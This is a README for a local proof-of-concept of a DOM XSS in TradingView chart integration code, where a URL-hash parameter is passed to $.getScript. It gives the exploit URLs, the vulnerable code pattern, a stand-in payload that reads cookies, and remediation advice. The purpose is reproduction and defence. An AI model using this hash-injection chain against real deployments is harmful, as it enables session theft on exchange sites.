# TradingView DOM XSS Local Reproduction

This project is a minimal local reproduction of the SlowMist TradingView XSS vulnerability report. The core vulnerability: the page reads `indicatorsFile` directly from `location.hash` and passes it to `$.getScript()` for dynamic loading, allowing attacker-controlled scripts to execute in the page context.

The exploitation chain is extremely short:

```
controllable hash param → JSON.parse passes → getScript loads dynamically → arbitrary JS execution
```

---

## Directory Structure

```
poc/
├── vulnerable.html   # Simulates the vulnerable chart page entry point
├── vulnerable.js     # Extracted critical vulnerability logic (parseHash → JSON.parse → getScript)
├── payload.js        # Local stand-in for attacker script
└── simulate.js       # Node.js simulation and verification script
```

---

## Quick Start

### Method 1: Browser Reproduction

1. Start a local HTTP server (to avoid `file://` protocol restrictions):

```bash
cd poc
python -m http.server 8080
```

2. Visit the following two URLs in a browser for comparison:

| Scenario | URL |
|----------|-----|
| Missing params (should error) | `http://localhost:8080/vulnerable.html#indicatorsFile=payload.js` |
| Full exploit chain (attack succeeds) | `http://localhost:8080/vulnerable.html#disabledFeatures=[]&enabledFeatures=[]&indicatorsFile=payload.js` |

**Expected Results:**

- **Missing params**: Page displays an error because `JSON.parse(undefined)` throws an exception
- **Full exploit chain**: `payload.js` executes successfully, page text changes to `payload.js executed`, DOM is modified

### Method 2: Node.js Verification (No Browser Required)

```bash
cd poc
node simulate.js
```

Outputs JSON results for two test cases:

**Case 1: Missing Parameters**

```json
{
  "name": "missing-json-params",
  "error": "\"undefined\" is not valid JSON",
  "loadedScripts": []
}
```

**Case 2: Full Exploit Chain**

```json
{
  "name": "valid-exploit-chain",
  "error": null,
  "loadedScripts": ["payload.js"],
  "xssResult": {
    "executed": true,
    "cookie": "session=demo-session; theme=light",
    "origin": "https://demo.exchange.local"
  },
  "bodyAttributes": {
    "data-pwned": "yes"
  }
}
```

---

## POC File Descriptions

### `vulnerable.js`

Simulates the dangerous logic in TradingView integration code:

```js
var urlParams = parseHash(location.hash);
JSON.parse(urlParams.disabledFeatures).forEach(...);
JSON.parse(urlParams.enabledFeatures).forEach(...);
$.getScript(urlParams.indicatorsFile).done(function () {});
```

Key issues:
- `disabledFeatures` and `enabledFeatures` are only used for pre-validation; any valid JSON will pass
- The value of `indicatorsFile` is passed directly to `getScript` without any whitelist or validation

### `payload.js`

Simulates what an attacker script can do after being loaded in the page context:

- Read `document.cookie`
- Modify the DOM (`body.setAttribute`)
- Write to the global variable `window.__xss_result`

This demonstrates that the attacker does not get an isolated script sandbox, but full execution privileges in the current page context.

### `simulate.js`

Simulates a minimal DOM environment in Node.js to specifically verify:

1. When `disabledFeatures` / `enabledFeatures` are missing, the chain errors out early
2. When all three parameters are present, the attacker script is loaded and executed

---

## Why This Vulnerability Has Real-World Impact

1. **Does not go through server-side template rendering**, making traditional server-side XSS defenses difficult to intercept
2. **Parameters come from `hash`**, which may not consistently enter backend logs like regular query parameters
3. **Trigger point is third-party feature script loading**, which developers can easily mistake for ordinary configuration
4. **If the vulnerable page and core business pages lack domain isolation**, the attack value is directly amplified

---

## Remediation Recommendations

1. **Do not put script URLs in frontend-controllable parameters**, and never pass them directly to `getScript`
2. **Use fixed whitelist mapping for feature scripts**, e.g., `indicator=basic` → internal static resource
3. **Apply strict schema validation to hash / query configuration items**, abort if invalid
4. **Isolate business pages and chart pages by domain**, reducing the risk of sharing sensitive contexts
5. **Implement CSP**, restricting script sources

Temporary mitigation: directly replace `getScript(urlParams.indicatorsFile)` with an uncontrollable constant.

---

## References

- SlowMist Original Report: [SlowMist Knowledge-Base](https://github.com/slowmist/Knowledge-Base)
